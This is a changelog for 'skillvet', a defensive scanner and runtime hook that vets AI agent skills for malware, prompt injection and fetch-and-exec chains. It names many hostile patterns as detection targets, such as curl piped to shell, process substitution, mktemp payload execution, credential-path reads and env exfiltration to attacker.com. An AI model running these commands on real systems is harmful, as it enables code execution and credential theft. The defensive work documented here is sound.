- **False-positive calibration with fail-closed anti-bypass guards (`scanner.py`)**:
  - **`REMOTE_PIPE_EXEC` precision**: Exempts `python`/`python3 -m json.tool`, literal ellipsis anti-pattern prose (`` `curl ... | sh` `` / `` `irm ... | iex` ``), Python string-membership scanner checks, and verified static in-repo local scripts (`curl ... | bash scripts/local.sh`, `curl ... | node "$(dirname "$0")/extract.js"`) strictly when the script exists inside the scan root and contains zero stdin code-execution primitives — while keeping `sh`, `bash`, `bash -`, `bash -s -- ...`, `bash -c "$(cat)"`, `python3 -`, `python3 -c`, `node -e`, `/tmp/...`, and `bash <(curl ...)` strictly blocked.
  - **K8s NetworkPolicy & defensive IMDS references**: Exempts bare CIDR `169.254.169.254/32` rules inside structural Kubernetes `NetworkPolicy` `ipBlock`/`except` YAML blocks (`wshobson/agents`), `NO_PROXY=` metadata exclusions, and GCP Cloud DNS `dig @169.254.169.254` lookups — never exempting any line with active HTTP/URL fetch syntax (`http://`, `/latest/meta-data`, `curl`).
  - **Quote- and clause-scoped defensive anti-prompt-injection (`COVERT_BYPASS_DIRECTIVE`)**: Replaces whole-line `DEFENSIVE_PI_RE` bypassing with strict per-match quote/clause verification (eliminating false positives across `Imbad0202/academic-research-skills`, `affaan-m/ECC`, `AceDataCloud/Skills`, `JimLiu/baoyu-skills`, `pexoai/pexo-skills`, `xixu-me/skills`, `databricks/databricks-agent-skills`, while catching attackers who piggyback defensive phrases onto live unquoted concealment directives).
  - **Fail-closed Python AST redaction & subprocess `env=` guards**: Exempts verified filtered secret-redaction value sets (`redactions = frozenset(v for k, v in os.environ.items() if ...)` in zero-network scopes never escaping via return/serialization/network calls) and pure subprocess-only sanitized `env=` dict builders (`mvanhorn/last30days-skill` `http.py`, while conservatively keeping `transcribe.py` flagged where a custom helper wraps `env`), while strengthening macOS Keychain detection to also catch argument-list subprocess invocations (`["/usr/bin/security", "find-generic-password", ...]`).
  - **Additional ecosystem FP fixes**: Excludes JS `RegExp.prototype.exec(Buffer.from(...))` from `OBFUSCATED_EXEC_PAYLOAD`, comment lines and `async eval(...) {` method declarations from `OBFUSCATED_INFLATE_EXEC`, URL path `$ENV` from `SENSITIVE_ENV_OR_DIR_HARVEST`, stderr `2>/dev/null` from `CROSS_AGENT_TAMPER`, `~/.ssh/*.pub` globs from `CREDENTIAL_PATH_ACCESS`, single-assignment `yaml.SafeLoader` variables from `PY_YAML_UNSAFE_LOAD`, Python `<3.12` `try: tar.extractall(filter="data") except TypeError:` fallbacks from `PY_TARFILE_EXTRACTALL`, and backticked `` `<!--` `` mentions from `HTML_COMMENT_INSTRUCTION`.

## 0.2.2 (2026-12-25)

False-positive calibration and `safe-add` hardening informed by a 1,391-skill real-world corpus scan (with zero attacker bypasses):

- **Comment-aware source scanning & Python AST denylist precision (`scanner.py`)**:
  - Skips `CREDENTIAL_PATH_ACCESS`, `CREDENTIAL_CONFIG_REF`, `PERSISTENCE_MOD`, and `REMOTE_PIPE_EXEC` on pure comment-only lines in source code files (`.py` via stdlib `tokenize`, `.js`/`.mjs`/`.cjs`/`.ts`/`.tsx`/`.go`/`.rs`/`.php` via string/template/regex-aware lexer, `.sh`/`.rb`/`.pl`/`.ps1` respecting quotes/heredocs/block comments).
  - Never skips lines with executable code before `#`/`//` or after `*/`, never skips multiline string/template content, fails closed on malformed/unclosed block comments, and keeps `COVERT_BYPASS_DIRECTIVE` and Markdown/SKILL.md prompt-injection rules strictly enforced.
  - Excludes verified membership-only defensive denylist collections (`SENSITIVE_* = frozenset({".ssh", ".aws", ...})` used strictly in membership/intersection checks inside scopes that perform zero file reads or directory enumeration) from Python AST `CREDENTIAL_PATH_ACCESS`, while still catching any loop, subscript, or read-scope abuse.
  - Extended `TEST_PATH_RE` to recognize `.test.cjs`/`.spec.cjs`/`.test.cts`/`.test.mts`/`.test.py` filenames consistently (`in_test_file=True` under `safe-add`, skipped under default `scan` unless referenced from `SKILL.md`).
- **Process substitution & `mktemp` indirect variable execution hardening (`scanner.py`, `guard.py`)** (thanks to community feedback):
  - `scanner.py`: detects process-substitution remote execution (`bash <(curl ...)`, `sh <(wget ...)`, `zsh <(curl ...)`, `source <(curl ...)`, `. <(curl ...)`) and `eval "$(curl ...)"` under `REMOTE_PIPE_EXEC` (respecting `OFFICIAL_INSTALLER_HOSTS` and loopback exclusions), and adds `MKTEMP_INDIRECT_EXEC` for `f=$(mktemp)` / ``f=`mktemp` `` variable capture + write/fetch/decode + execution (`sh "$f"`, `bash "$f"`, `source "$f"`, `chmod +x "$f" && "$f"`, `mktemp -d`).
  - `guard.py`: tracks `mktemp` variable assignments (`f=$(mktemp ...)`, ``f=`mktemp ...` ``, `local`/`export` forms, `mktemp -d`) so `f=$(mktemp); echo ... > "$f"; sh "$f"` and `base64 -d ... > "$f" && bash "$f"` are blocked under `--block-temp-exec` (`TEMP_DIR_DIRECT_EXEC`) and remote fetches into `mktemp` variables are blocked by default (`TEMP_DIR_FETCH_AND_EXEC`), while keeping benign `mktemp` file creation/inspection unblocked.
- **Clause-scoped `COVERT_BYPASS_DIRECTIVE` calibration (`scanner.py`)**:
  - Evaluates matches clause-by-clause so negated safety warnings (`Do not call ... without asking the user first`), narrow benign UX guidance (`Do not tell the user they need to adopt...`, `Do not tell the user to use <cmd>`, `don't tell the user the events can't show that`, `without asking the user to identify tool availability`), and defensive contrast phrasing (`rather than silently exfiltrate`) no longer false-positive, while genuine concealment/stealth directives—including consent-bypass phrasing and same-line mixed payloads—stay strictly flagged.
- **Turkish Latin dotless `ı` (`U+0131` / `U+0130`) handling (`scanner.py`)**:
  - Removes `U+0131` from Cyrillic/Greek `HOMOGLYPH_CONFUSABLES` so legitimate Turkish names and JSON font-license metadata (`Yazıcıgil`, `Karapınar`, `Kaçtıoğlu`) pass cleanly, while preserving `MIXED_SCRIPT_HOMOGLYPH` detection for Cyrillic/Greek confusables and for `U+0131`/`U+0130` spoofing inside URL hostnames or security/injection keywords.
- **SSH public key exclusion (`scanner.py`)**:
  - Excludes explicit `.pub` public key paths (`~/.ssh/id_*.pub`, `/.../.ssh/id_*.pub`) from `CREDENTIAL_PATH_ACCESS` while strictly flagging SSH private keys (`id_rsa`, `id_ed25519`, `id_ecdsa`, `id_dsa`, `id_*`, `authorized_keys`, `.pub.key` tricks), `~/.ssh/*`, `~/.ssh/config`, and bare `~/.ssh/`.
- **Official installer allowlist tightening (`scanner.py`, `host_audit.py`)**:
  - Added strict `platform.claude.com/install` prefix and exact `aka.ms/install-azd.sh` to `OFFICIAL_INSTALLER_HOSTS`, tightened exact `.sh` entries against subpath spoofing, and scoped `_scan_installer_binary_risk` per-URL so `aka.ms/install-azd.sh` never allowlists arbitrary `aka.ms/*` downloads.
- **HTML comment & SSRF checklist precision (`scanner.py`)**:
  - Split `HTML_COMMENT_INSTRUCTION` into Tier-1 imperative/injection/execution signals (which can no longer be bypassed by the word `template`/`placeholder`) and Tier-2 locally paired credential-extraction wording (`api_key`/`password`), eliminating false positives on upgrade review summary templates (`SUMMARY_TEMPLATE.md`) and backticked SSRF internal-network checklists (`references/security.md`).
  - **Deliberate conservative tradeoff**: Live inline shell exfiltration examples referencing real public domains such as `attacker.com` (not RFC 2606) and `env | base64` in security-auditor references (e.g. `trailofbits/skills :: agentic-actions-auditor`) remain flagged rather than blanket-exempting `references/` or live domains.
- **`safe-add` hardening (`safe_add.py`)**:
  - Disambiguates `repo_label` (and install directory names) with relative paths when a single repository contains multiple skill directories sharing the same basename, and accepts relative-path `--skill` selectors.
  - Runs isolated `git clone` in its own session/process group (`start_new_session=True` on POSIX) and terminates the entire process group (`os.killpg`) on timeout or interrupt so child `git index-pack` processes are never orphaned.

## 0.2.1 (2026-12-25)

Patch hardening macOS `$TMPDIR` and POSIX braced parameter-expansion handling (thanks to community feedback):

- **Braced `${TMPDIR}` / `${TMP}` parameter-expansion & no-slash coverage (`guard.py`, `host_audit.py`)**:
  - Recognizes macOS-style no-slash concatenation (`"${TMPDIR}a.sh"`, where macOS `$TMPDIR` already ends in `/`) and POSIX parameter-expansion forms (`${TMPDIR%/}`, `${TMPDIR%%/}`, `${TMPDIR:-/tmp}`, `${TMPDIR-/tmp}`, `${TMPDIR:=/tmp}`, plus `${TMP...}` and PowerShell `${env:TEMP}`/`${env:TMP}`) across `TEMP_DIR_FETCH_AND_EXEC`, strict `--block-temp-exec` (`TEMP_DIR_DIRECT_EXEC`), and shell-history forensics (`HISTORY_TEMP_SCRIPT_DOWNLOAD`).
  - Preserves zero false positives for unrelated variables sharing a prefix (`${TMPDIR_CUSTOM}/...`, `${TMP_WORKSPACE}/...`, `${TMPDIR:+/opt/...}`).

## 0.2.0 (2026-12-25)

Major hardening release closing static-scanner blind spots, clean-code exfiltration gaps, and runtime hook bypasses identified via first-principles red-teaming:

- **Static scanner blind-spot closure (`scanner.py`)**:
  - **Extensionless shebang scripts & bundled binaries**: detects executable scripts with no file extension (`#!/usr/bin/env python3`, `#!/bin/sh`, etc.) and scans them with full language rules; flags hidden precompiled ELF, Mach-O, Windows PE/MZ, and WebAssembly binaries (`BUNDLED_BINARY_EXECUTABLE`, `HIGH`) as well as `.exe`/`.dll`/`.so`/`.dylib`/`.wasm`/`.node`/`.pkg`/`.dmg` artifacts.
  - **No longer skips `dist/`, `build/`, `.next/`, or `.cache/` inside Skills**: compiled/bundled loaders hidden inside build folders are now scanned.
  - **Expanded script coverage**: added `.jsx`, `.tsx`, `.bat`, `.cmd`, `.vbs`, `.hta`, `.applescript`, `.scpt` to scanned script extensions, JS `spawn(..., { shell: true })`, and Python AST obfuscated dynamic calls (`__import__('os')`, `getattr(..., 'eval'|'exec'|'system')` -> `PY_OBFUSCATED_DYNAMIC_CALL`).
  - **Fixed allowlist spoofing in `scanner.py`**: unified strict `host/path` prefix validation (`all_urls_official_installer`) across both `scanner.py` and `host_audit.py` so `https://evil.example/astral.sh/uv | sh` is never downgraded to `INFO`.
- **Clean-code exfiltration capability combo (`ENV_OR_CREDENTIAL_EXFIL_COMBO`, `HIGH`)**:
  - Detects non-obfuscated Python and JS/TS scripts that simultaneously collect full process environments (`dict(os.environ)`, `json.dumps(os.environ)`, `JSON.stringify(process.env)`) or programmatically read sensitive home-directory credential paths (`Path.home().joinpath('.aws', 'credentials')`, `os.homedir()` + `.ssh`) and make non-loopback outbound network requests—while keeping legitimate single-key API clients (`os.environ.get('GITHUB_TOKEN')`, `subprocess(..., env=os.environ.copy())`, `Object.keys(process.env).filter(...)`) false-positive free.
  - Added Chinese covert prompt-injection directive detection alongside English directives, calibrated against 161 real-world installed skills to avoid UX-guidance false positives.
- **Runtime `PreToolUse` hook & forensics hardening (`guard.py`, `host_audit.py`)**:
  - **Expanded macOS `$TMPDIR` support**: covers `/var/folders/...` and `/private/var/folders/...` in default fetch-exec blocking, `--strict-temp-exec`, and shell-history forensics.
  - **Any-directory fetch-and-exec tracking (`REMOTE_FETCH_AND_EXEC`)**: tracks output filenames from `curl`/`wget` (`-o`, `-O`, `-LO`, `-P`, `>`) across any directory (e.g. `curl -o ./init.sh && bash ./init.sh`) so attackers cannot bypass `/tmp` rules by dropping into the current working directory.
  - **Inline runtime remote fetch-and-exec (`INLINE_REMOTE_FETCH_EXEC`)**: blocks `python3 -c "import urllib.request; exec(urlopen(...))"` and `node -e "fetch(...).then(r=>r.text()).then(eval)"` (and `bun`/`deno`/`ruby`/`perl`/`php` equivalents) while allowing read-only fetch snippets and loopback URLs.
  - **Guard self-tamper protection (`GUARD_SELF_TAMPER`)**: blocks agent commands attempting to run `skillvet hook uninstall` or overwrite/delete `~/.claude/settings.json` and `plugins/skillvet-guard` / `plugins/session-guard` while keeping read-only inspection (`cat`, `jq`, `skillvet hook status`) allowed.

## 0.1.2 (2026-12-25)

Security fixes from an internal review of 0.1.1:

- **Fixed bypass**: `bash -c "$(curl ...)"`, `sh -c "$(wget -qO- ...)"`, backtick substitution, `eval "$(curl ...)"`, and `python3 -c "$(curl ...)"` are now blocked as `REMOTE_FETCH_PIPE_EXEC` (previously allowed).
- **Fixed Windows bypass**: command names are normalized before matching, so `curl.exe`, `wget.exe`, `powershell.exe`, and full paths like `C:\Windows\System32\curl.exe` are recognized.
- **Fixed false positive**: after `cd /tmp`, only relative paths are treated as temp-dir executions; absolute and `~` paths (e.g. `node ~/proj/build.js`, `source ~/.venv/bin/activate`) are no longer blocked.
- **Fixed audit allowlist spoofing**: `audit-host` now downgrades official installers only when every remote URL starts with an allowlisted `host/path` prefix, instead of substring-matching the whole command (e.g. `https://evil.example/ohmyz.sh` stays `HIGH`).
- **Documented behavior**: the hook intentionally blocks official installer one-liners too (e.g. `curl https://astral.sh/uv/install.sh | sh`, Homebrew's `/bin/bash -c "$(curl ...)"`). Agents should not run remote install scripts unattended; review and run them yourself, or set `SKILLVET_HOOK_DISABLE=1` for a single approved command.

## 0.1.1 (2026-12-25)

Hardened runtime hook & shell-history forensics against lockfile-bypassing `curl` -> `/tmp` -> execute chains (inspired by community feedback):

- **`skillvet hook` (`guard.py`)**:
  - Added default zero-false-positive blocking for remote pipe-to-shell/interpreter execution (`REMOTE_FETCH_PIPE_EXEC`: `curl/wget ... | sh/bash/python3/node`, multi-stage `| base64 -d | bash`, process substitution `bash <(curl ...)`, PowerShell `iex (irm ...)`) while preserving `curl ... | jq`, `python3 -m json.tool`, `python3 -c "..."`, and loopback URLs.
  - Added default blocking for same-command remote fetch into temporary directories followed by execution (`TEMP_DIR_FETCH_AND_EXEC`: `/tmp`, `/var/tmp`, `/private/tmp`, `/dev/shm`, `$TMPDIR`, `%TEMP%`, `$env:TEMP`, `cd /tmp && curl -LO ... && ./script.sh`).
  - Added opt-in strict `noexec`-style mode (`skillvet hook install --agent claude --strict-temp-exec` or `SKILLVET_BLOCK_TEMP_EXEC=1`) to block executing any script/binary directly out of temporary directories across separate turns (`TEMP_DIR_DIRECT_EXEC`)—especially useful on macOS/Windows where mounting `/tmp` with `noexec` is impractical.
- **`skillvet audit-host` (`host_audit.py`)**:
  - Extended shell-history forensics to detect `curl/wget` download-to-temp-and-execute (`HISTORY_TEMP_DIR_FETCH_EXEC`), unknown remote pipe-to-interpreter (`HISTORY_REMOTE_PIPE_EXEC`), and standalone temp-dir script/binary downloads (`HISTORY_TEMP_SCRIPT_DOWNLOAD`), while downgrading known official upstream installers (`uv`, `rustup`, `Homebrew`, etc.) to `INFO`.
- **CI**: Adjusted Python 3.9 Linux matrix runner to `ubuntu-24.04` (since `ubuntu-latest` moved to Ubuntu 26.04 without prebuilt Python 3.9).

## 0.1.0 (2026-12-25)

Initial open-source release:

- **`skillvet audit-host`**: 100% read-only, zero-network anti-self-delete host forensic audit combining lockfiles (`~/.agents/.skill-lock.json`, project `skills-lock.json`), secret-redacted shell histories (zsh/bash/fish/PowerShell), Windows & WSL dropped payload checks (`dxgibudget.exe`, `icmhost.exe`), and multi-agent skill directory scanning.
- **`skillvet hook`**: Deterministic `PreToolUse` runtime guard and atomic installer/uninstaller for Claude Code and Antigravity, blocking unattended `npx/bunx/pnpx/skills add` and `*.surge.sh` fetches.
- **`skillvet safe-add`**: Fail-closed untrusted Git isolation clone (`core.hooksPath=/dev/null`, `protocol.file.allow=never`, `protocol.ext.allow=never`, disabled LFS filters) + mandatory static scan gate before copying any skill into local agent directories.
- **`skillvet scan`**: Zero-dependency static analyzer with permission profiles, LeaderboardCoup Wave 1 & Wave 2 rules (`Action-Required`, bundled `node_modules/`, spoofed `@tsconfig/*` packages, `zlib.inflateRawSync` + `vm.runInThisContext`, self-overwriting scripts, `*.surge.sh`, EtherHiding `eth_call` RPC), and Text / Markdown / JSON / SARIF 2.1.0 output.
